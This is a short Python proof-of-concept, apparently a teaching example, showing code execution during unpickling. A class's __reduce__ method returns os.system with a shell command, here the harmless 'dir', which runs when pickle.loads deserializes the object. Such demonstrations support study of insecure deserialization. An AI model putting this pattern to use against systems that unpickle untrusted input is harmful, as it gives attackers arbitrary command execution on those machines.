import pickle
import os
# Malicious class with a payload
class Malicious:
   def __reduce__(self):
       return (os.system, ('dir',))
# Serialize the malicious object
data = pickle.dumps(Malicious())
# Deserialize and execute the malicious payload
pickle.loads(data)
